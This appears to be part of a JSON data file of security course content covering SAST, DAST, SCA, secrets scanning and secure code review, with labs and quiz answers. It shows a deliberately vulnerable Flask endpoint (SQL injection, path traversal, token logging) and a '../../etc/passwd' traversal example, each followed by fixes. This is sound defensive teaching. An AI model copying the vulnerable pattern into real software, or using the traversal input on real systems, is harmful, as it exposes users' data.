      "SAST tools parse code into a model and run rules. Simple tools match patterns; better ones do **taint analysis**: they track data from a **source** (an HTTP parameter) through the program to a **sink** (a SQL execute call, a shell command, an HTML response) and report if no **sanitiser** cleans it on the way. Free options include Semgrep Community Edition (pattern rules for many languages; Semgrep's commercial tiers add cross-file analysis), GitHub CodeQL (free for public repositories; it treats code as a database you query), Bandit for Python and SpotBugs with Find Security Bugs for Java; commercial ones include Checkmarx, Veracode and Snyk Code. A Semgrep rule looks like this:",
      {
        "code": "rules:\n  - id: python-sqli-string-concat\n    languages: [python]\n    severity: ERROR\n    message: SQL built with string concatenation; use parameterised queries\n    patterns:\n      - pattern: $CUR.execute($Q + ...)",
        "lang": "yaml"
      },
      "Strengths: runs early (even in the IDE), points to the exact line, covers code paths testers never reach. Weaknesses: **false positives** (it cannot always know a value is safe), **false negatives** for logic flaws like IDOR or business-flow abuse, and no view of configuration or runtime.",
      {
        "h": "DAST: testing the running app"
      },
      "DAST tools crawl the app, then send attack payloads to each input and watch responses. **ZAP** (Zed Attack Proxy, formerly OWASP ZAP) is free and open source, has a baseline scan (passive, safe for CI) and a full active scan; Burp Suite Professional's scanner is a widely used paid option; Nuclei runs community templates for known issues. Strengths: finds real, exploitable issues and misconfigurations (missing headers, verbose errors) regardless of language. Weaknesses: needs a running environment, struggles with login flows and single-page apps unless configured, slow, and can damage data, so **never actively scan production or anything you do not own or have written permission to test**.",
      {
        "code": "# ZAP baseline scan (passive) against your own local test app, using the official container image\ndocker run --rm -t ghcr.io/zaproxy/zaproxy:stable zap-baseline.py -t http://host.docker.internal:3000",
        "lang": "bash"
      },
      {
        "h": "SCA and secrets scanning"
      },
      "SCA reads **manifests and lock files** (`package-lock.json`, `requirements.txt`, `pom.xml`, `go.sum`) to build the full dependency tree, including **transitive dependencies** (libraries your libraries use), then matches against databases such as the GitHub Advisory Database, OSV and the NVD. Tools: GitHub Dependabot, OWASP Dependency-Check, Trivy, Grype, `npm audit`, `pip-audit`, Snyk. Prioritise by whether the vulnerable function is actually reachable, whether a public exploit exists (CISA's Known Exploited Vulnerabilities catalogue, EPSS scores), and exposure. The output can also be an SBOM (Supply chain topic).",
      "Secrets scanners use regular expressions for known key formats plus entropy checks for random-looking strings, and some verify whether a found key is live. Tools: Gitleaks, TruffleHog, GitHub secret scanning with push protection (blocks the push before the secret lands). Scan the **whole Git history**, because deleting a file in a later commit does not remove the secret from history. Any real secret found must be **rotated**, not just removed.",
      {
        "code": "gitleaks detect --source . --report-path gitleaks.json   # scan repo including history\ntrufflehog git file://. --only-verified                    # report only keys that still work",
        "lang": "bash"
      },
      {
        "h": "Putting it in the pipeline"
      },
      "A practical order in GitHub Actions: secrets scan and SAST on every pull request (fast, block on new high-severity findings only), SCA on every pull request and nightly, DAST baseline against a deployed test environment after merge, full DAST and manual pen testing before major releases. Results can be uploaded as **SARIF** (Static Analysis Results Interchange Format) so they appear in GitHub's Security tab. Use a **baseline** so old findings do not block new work, and fix them through a tracked backlog.",
      {
        "h": "Triage and common mistakes"
      },
      "Every finding needs a decision: true positive (fix, with an owner and due date by severity), false positive (suppress with a reason in code, for example a `nosemgrep` comment with justification), or accepted risk (documented). Mistakes: turning on every rule and drowning developers in noise until they ignore the tool; blocking builds on old findings; trusting a clean scan as proof of security; scanning only the main branch; and removing a leaked key from code without rotating it. AI is changing this field: SAST vendors and GitHub now offer AI-suggested fixes, and LLM-based reviewers can find some logic bugs, but they also produce confident false positives, so keep a human in the triage loop."
    ],
    "terms": [
      [
        "SAST",
        "Static application security testing: analysing source code for vulnerabilities without running it."
      ],
      [
        "DAST",
        "Dynamic application security testing: attacking a running application from the outside to find vulnerabilities."
      ],
      [
        "SCA",
        "Software composition analysis: identifying open-source dependencies and their known vulnerabilities and licences."
      ],
      [
        "Secrets scanning",
        "Searching code, history and artefacts for credentials such as API keys and passwords."
      ],
      [
        "IAST",
        "Interactive application security testing: an agent inside the running app that observes data flow during tests."
      ],
      [
        "Taint analysis",
        "Tracking untrusted data from where it enters (source) to dangerous functions (sinks) to see if it is cleaned on the way."
      ],
      [
        "Source and sink",
        "In code analysis, a source is where untrusted input enters; a sink is a function where that input could cause harm."
      ],
      [
        "False positive",
        "A tool reports a vulnerability that is not real."
      ],
      [
        "False negative",
        "A real vulnerability the tool fails to report."
      ],
      [
        "Transitive dependency",
        "A library your code does not use directly but that one of your dependencies needs."
      ],
      [
        "Lock file",
        "A file recording exact versions of every installed dependency, such as package-lock.json."
      ],
      [
        "NVD",
        "National Vulnerability Database: the US government's database of CVE details and scores."
      ],
      [
        "EPSS",
        "Exploit Prediction Scoring System: an estimated probability that a vulnerability will be exploited in the wild soon."
      ],
      [
        "SARIF",
        "Static Analysis Results Interchange Format: a standard JSON format for security tool results."
      ],
      [
        "Push protection",
        "A GitHub feature that blocks a git push when it detects a supported secret in the commits."
      ]
    ],
    "lab": {
      "title": "Wire SAST, SCA and secrets scanning into GitHub Actions",
      "cost": "Free",
      "steps": [
        "Create a new public GitHub repository `appsec-pipeline-lab` and push a small Python Flask app containing one deliberate SQL injection (string-concatenated query), an old dependency in requirements.txt (for example an old Flask or Jinja2 version with published advisories), and a fake AWS-style key such as the documented example `AKIAIOSFODNN7EXAMPLE` in a config file.",
        "Enable Dependabot alerts and secret scanning in Settings, Code security. Note what appears in the Security tab.",
        "Add `.github/workflows/security.yml` with three jobs: Semgrep (`semgrep scan --config p/python --sarif --output semgrep.sarif`, then upload with github/codeql-action/upload-sarif), Gitleaks (the gitleaks/gitleaks-action), and pip-audit (`pip install pip-audit && pip-audit -r requirements.txt`). These install inside the GitHub runner, not on your machine.",
        "Open a pull request and check which jobs fail and which findings appear in the Security tab.",
        "Fix the SQL injection with a parameterised query, upgrade the dependency, remove the fake key, and push again. Note that Gitleaks still finds the key in history.",
        "Enable CodeQL default setup (Settings, Code security, Code scanning) and compare its findings with Semgrep's.",
        "Write a short triage note for each finding: true or false positive, severity, fix."
      ],
      "verify": "The first pull request shows failed security jobs with findings in the Security tab; after your fixes Semgrep and pip-audit pass, and you can explain why the key is still in history and what rotation would mean for a real key."
    },
    "resources": [
      {
        "t": "Semgrep documentation",
        "u": "https://semgrep.dev/docs/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "About code scanning with CodeQL (GitHub Docs)",
        "u": "https://docs.github.com/en/code-security/code-scanning/introduction-to-code-scanning/about-code-scanning-with-codeql",
        "k": "Docs",
        "free": true
      },
      {
        "t": "GitHub code security documentation",
        "u": "https://docs.github.com/en/code-security",
        "k": "Docs",
        "free": true
      },
      {
        "t": "ZAP getting started",
        "u": "https://www.zaproxy.org/getting-started/",
        "k": "Tool",
        "free": true
      },
      {
        "t": "Gitleaks",
        "u": "https://github.com/gitleaks/gitleaks",
        "k": "Tool",
        "free": true
      },
      {
        "t": "TruffleHog",
        "u": "https://github.com/trufflesecurity/trufflehog",
        "k": "Tool",
        "free": true
      },
      {
        "t": "OWASP Dependency-Check",
        "u": "https://owasp.org/www-project-dependency-check/",
        "k": "Tool",
        "free": true
      },
      {
        "t": "Trivy",
        "u": "https://github.com/aquasecurity/trivy",
        "k": "Tool",
        "free": true
      }
    ],
    "check": [
      {
        "q": "Compare SAST and DAST: when does each find what the other misses?",
        "a": "SAST reads code, so it finds issues early, points to the exact line and covers paths testers never reach, but it produces false positives and cannot see runtime configuration. DAST tests the running app, so it finds real exploitable issues and misconfigurations like missing headers or verbose errors, but needs a deployed environment and misses code it cannot reach. Neither finds most business-logic flaws like IDOR well, which is why manual testing and review remain necessary."
      },
      {
        "q": "A developer removed a leaked AWS key in a new commit. Is the problem solved?",
        "a": "No. The key is still in Git history and possibly in forks, clones and caches, and bots scan public repositories quickly. The key must be deactivated and rotated, CloudTrail checked for any use of it, and the workload moved to roles or a secrets manager. Rewriting history is optional clean-up, not the fix."
      },
      {
        "q": "SCA reports 300 vulnerable dependencies. How do you prioritise?",
        "a": "Focus first on vulnerabilities that are reachable from your code, have known exploits (for example in CISA's KEV catalogue or with high EPSS), and are in internet-facing services handling sensitive data. Fix in bulk by upgrading direct dependencies that pull in many vulnerable transitive ones. Use automated update pull requests such as Dependabot and set a baseline so new issues are blocked while old ones are worked down."
      },
      {
        "q": "Developers complain the SAST tool blocks every pull request with noise. What do you change?",
        "a": "Tune it: start with a small set of high-confidence rules, block only on new high-severity findings, baseline existing findings into a backlog, and suppress confirmed false positives with recorded reasons. Review rule performance regularly and add custom rules for patterns that matter in your codebase. A trusted, quiet tool is more useful than a loud one people ignore."
      },
      {
        "q": "Why should you never run an active DAST scan against a production system without approval?",
        "a": "Active scans send attack payloads that can create, change or delete data, trigger emails, lock accounts and degrade performance. Testing systems you are not authorised to test can also be illegal. Run active scans against a dedicated test environment, and only with written permission and an agreed scope and time window for anything else."
      }
    ]
  },
  "w-review": {
    "bg": "Automated tools miss whole classes of bugs, especially broken access control and business logic flaws, because they do not understand what the code is supposed to do. Secure code review is a human reading code with an attacker's eye, usually during pull request review, and it remains one of the most effective ways to catch these issues before they ship. Formal code inspection dates back to the 1970s; security-focused review became standard practice with the OWASP Code Review Guide and the OWASP Application Security Verification Standard (ASVS). Cloud security engineers review application code, Lambda functions, infrastructure code and pipeline definitions, and the final project of this phase asks you to fix real bugs in code, so this is where everything from the phase comes together.",
    "explain": [
      {
        "h": "What you are looking for"
      },
      "You already know the bug classes from the OWASP Top 10 and API topics. In review you look for where they appear in code. A reliable approach is to review by **data flow** and by **security-relevant areas**, not line by line from the top:",
      {
        "ul": [
          "**Entry points**: every route, handler, message consumer and scheduled job. What input does each accept?",
          "**Authentication and session handling**: login, password reset, token validation, logout.",
          "**Authorisation**: every endpoint that reads or changes data. Is there an ownership or role check, and is it on the server?",
          "**Dangerous sinks**: SQL and NoSQL queries, shell commands, file paths, HTML templates, URL fetches, deserialisation, `eval`.",
          "**Secrets and crypto**: hard-coded keys, weak hashing, home-made encryption, insecure randomness (`random` instead of `secrets` in Python).",
          "**Error handling and logging**: does it fail closed, avoid leaking stack traces, and log security events without logging passwords or tokens?",
          "**Infrastructure and pipeline code**: IAM policies with wildcards, public buckets, security groups open to the internet, workflow files that run untrusted pull request code with secrets."
        ]
      },
      {
        "h": "A worked review"
      },
      "Here is a small Flask endpoint. Read it and list issues before reading on:",
      {
        "code": "@app.route(\"/api/invoices/<invoice_id>/download\")\n@login_required\ndef download_invoice(invoice_id):\n    row = db.execute(f\"SELECT path FROM invoices WHERE id = {invoice_id}\").fetchone()\n    path = \"/srv/invoices/\" + request.args.get(\"file\", row[\"path\"])\n    app.logger.info(f\"user {current_user.email} token {request.headers.get('Authorization')}\")\n    try:\n        return send_file(path)\n    except Exception as e:\n        return str(e), 500",
        "lang": "python"
      },
      {
        "ul": [
          "**SQL injection** (A05): `invoice_id` goes straight into an f-string query. Fix: parameterised query.",
          "**IDOR / BOLA** (A01): logged in is checked, but not that the invoice belongs to `current_user`. Fix: `WHERE id = ? AND owner_id = ?`.",
          "**Path traversal**: the optional `file` parameter lets `../../etc/passwd` escape the folder. Fix: do not take paths from users; look up by ID, or resolve the path and check it stays inside the base directory.",
          "**Sensitive data in logs** (A09): the bearer token is written to logs, where anyone with log access could reuse it. Fix: never log credentials; log user ID and request ID.",
          "**Information leakage on error** (A10): the exception text is returned to the client. Fix: generic error message to the user, details to the logs."
        ]
      },
      "The fixed version:",
      {
        "code": "@app.route(\"/api/invoices/<int:invoice_id>/download\")\n@login_required\ndef download_invoice(invoice_id):\n    row = db.execute(\"SELECT path FROM invoices WHERE id = ? AND owner_id = ?\",\n                     (invoice_id, current_user.id)).fetchone()\n    if row is None:\n        abort(404)            # same response for 'not yours' and 'not found'\n    base = Path(\"/srv/invoices\").resolve()\n    full = (base / row[\"path\"]).resolve()\n    if not full.is_relative_to(base):\n        abort(400)\n    app.logger.info(\"invoice_download user_id=%s invoice_id=%s\", current_user.id, invoice_id)\n    return send_file(full)",
        "lang": "python"
      },
      {
        "h": "Using ASVS as a checklist"
      },
      "The **OWASP Application Security Verification Standard (ASVS)** is a list of testable security requirements organised by area (authentication, session management, access control, validation and encoding, cryptography, error handling and logging, data protection, configuration and more), with three levels: Level 1 for all apps, Level 2 for apps handling sensitive data (most business apps), Level 3 for the most critical systems. Version 5.0 was released in 2025. Teams pick the relevant requirements and use them as a review checklist and as acceptance criteria. Cite the requirement in your review comment so the developer can read the reasoning.",
      {
        "h": "How to run a review that helps"
      },
      {
        "ul": [
          "**Scope first**: read the pull request description and the threat model; focus on changed trust boundaries and new entry points.",
          "**Use tools to point, humans to judge**: run SAST and secrets scanning first, then spend human time on authorisation, business logic and design.",
          "**Follow the data**: trace each new input from source to sink across files.",
          "**Write actionable comments**: what is wrong, why it matters (impact), how to fix it, with a link to a cheat sheet. Rate severity so blockers are clear.",
          "**Check the tests**: ask for a unit test proving the fix, for example a test that user A gets 404 for user B's invoice.",
          "**Be kind and specific**: developers should finish the review having learned something, not feeling attacked. This matters more than any tool for long-term security."
        ]
      },
      {
        "h": "Tools and the AI era"
      },
      "Traditional: reading code in the pull request view, grep for risky functions (`execute(`, `subprocess`, `eval(`, `pickle.loads`, `innerHTML`, `dangerouslySetInnerHTML`). Current: Semgrep and CodeQL to find candidate locations and write custom rules for patterns you keep seeing, so a bug found once by a human is caught automatically forever. AI-era: AI coding assistants generate a large share of new code and can introduce insecure patterns, while AI review bots can point out issues and suggest fixes. Use AI review as a first pass that you verify, check AI-generated code with the same rigour as human code, and watch for new risks such as packages that an AI suggested but that do not exist (attackers register such names, sometimes called slopsquatting).",
      {
        "h": "Common mistakes"
      },
      {
        "ul": [
          "Reviewing only style and missing authorisation entirely.",
          "Approving because the SAST check is green.",
          "Fixing the instance but not the pattern: search the codebase for the same mistake elsewhere.",
          "Blocking on low-risk issues and losing developers' trust."
        ]
      }
    ],
    "terms": [
      [
        "Secure code review",
        "Reading source code specifically to find security weaknesses, usually during pull request review."
      ],
      [
        "Pull request",
        "A proposed set of code changes in a Git platform that teammates review and approve before merging."
      ],
      [
        "Entry point",
        "Any place where external input enters the code, such as a web route, API handler or message consumer."
      ],
      [
        "Path traversal",
        "Using sequences like ../ in a file path input to read or write files outside the intended folder."
      ],
      [
        "Fail closed",
        "Designing error handling so that if something goes wrong, access is denied rather than allowed."
      ],
      [
        "ASVS",
        "OWASP Application Security Verification Standard: a catalogue of testable application security requirements at three levels."
      ],
      [
        "Severity",
        "A rating of how serious a finding is, based on likely impact and how easy it is to exploit."
      ],
      [
        "Custom rule",
        "A SAST rule written by your team to catch a pattern specific to your codebase."
      ],
      [
        "f-string",
        "A Python string literal that inserts variable values directly into text, which is unsafe for building queries."
      ],
      [
        "Deserialisation",
        "Turning stored or transmitted data back into program objects; unsafe with untrusted data in formats like Python pickle."
      ],
      [
        "Slopsquatting",
        "Registering package names that AI coding assistants tend to invent, so that code using the made-up name installs attacker code."
      ],
      [
        "Regression test",
        "An automated test that proves a fixed bug stays fixed in future changes."
      ]
    ],
    "lab": {
      "title": "Review and fix vulnerable code",
      "cost": "Free",
      "steps": [
        "Clone OWASP NodeGoat (`git clone https://github.com/OWASP/NodeGoat`) or use the Juice Shop source from GitHub; you only need to read the code, not run it.",
        "Pick one feature (for example NodeGoat's allocations or profile routes). List every route and what input it takes.",
        "For each route, check: authentication, object-level authorisation, injection sinks, output encoding, error handling and logging. Use grep for risky functions, for example `grep -rn \"eval(\\|\\$where\\|exec(\" app/`.",
        "Run Semgrep on the folder in CloudShell or a GitHub Actions run (`semgrep scan --config p/javascript`) and compare its findings with your manual list. Note which bugs only you found.",
        "Write review comments for three issues in this format: issue, impact, fix, ASVS requirement or cheat sheet reference, severity.",
        "In your own fork, fix the three issues and add a test or a short manual test case for each.",
        "Write one custom Semgrep rule that would catch one of the patterns you fixed and confirm it fires on the original code but not on your fix."
      ],
      "verify": "You have three written review comments with severity and references, three fixes in your fork, and a custom Semgrep rule that flags the old code but not the fixed code."
    },
    "resources": [
      {
        "t": "OWASP Secure Code Review Cheat Sheet",
        "u": "https://cheatsheetseries.owasp.org/cheatsheets/Secure_Code_Review_Cheat_Sheet.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP Code Review Guide",
        "u": "https://owasp.org/www-project-code-review-guide/",
        "k": "Book",
        "free": true
      },
      {
        "t": "OWASP Application Security Verification Standard (ASVS)",
        "u": "https://owasp.org/www-project-application-security-verification-standard/",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP SQL Injection Prevention Cheat Sheet",
        "u": "https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP Cross Site Scripting Prevention Cheat Sheet",
        "u": "https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html",
        "k": "Docs",
        "free": true
      },
      {
        "t": "OWASP NodeGoat",
        "u": "https://github.com/OWASP/NodeGoat",
        "k": "Lab",
        "free": true
      },
      {
        "t": "CWE Top 25 Most Dangerous Software Weaknesses",
        "u": "https://cwe.mitre.org/top25/",
        "k": "Docs",
        "free": true
      }
    ],
    "check": [
      {
        "q": "How do you approach reviewing a large pull request for security?",
        "a": "Start with the description and threat model to understand what changed and which trust boundaries it touches. Run automated tools first, then trace new inputs from entry points to sinks and check authentication and authorisation on every new or changed endpoint. Focus human time on access control and business logic, which tools miss, and leave clear, prioritised comments."
      },
      {
        "q": "What bugs are automated tools worst at finding, and why?",
        "a": "Broken access control such as IDOR, and business logic flaws like skipping a payment step or abusing a discount. Tools do not know who should own which data or what the intended workflow is, so the code looks valid to them. A reviewer who understands the business rules can spot missing checks."
      },
      {
        "q": "You find SQL injection in one endpoint. What else do you do besides fixing it?",
        "a": "Search the codebase for the same pattern, because the same developer or copied code often repeats it. Add a regression test and a custom SAST rule so it cannot return. Check logs for signs it was exploited, and consider whether the team needs a short training or a safer database helper as the default."
      },
      {
        "q": "Write a good review comment for a missing ownership check.",
        "a": "\"GET /api/invoices/{id} checks login but not ownership, so any user can download any invoice by changing the ID (IDOR, OWASP A01, ASVS access control). Impact: exposure of all customers' invoices. Fix: query with both id and current_user.id and return 404 if no row; please add a test that user A cannot fetch user B's invoice. Severity: high, blocking.\""
      },
      {
        "q": "How should a team treat AI-generated code in review?",
        "a": "With the same rigour as human code, because AI assistants can produce injection, weak crypto and missing authorisation, and may suggest packages that do not exist. Check every new dependency is real and trusted, run the normal tests and scanners, and make the human author responsible for understanding the code they submit. AI review tools are a useful first pass but not an approval."
      }
    ]
  }
});
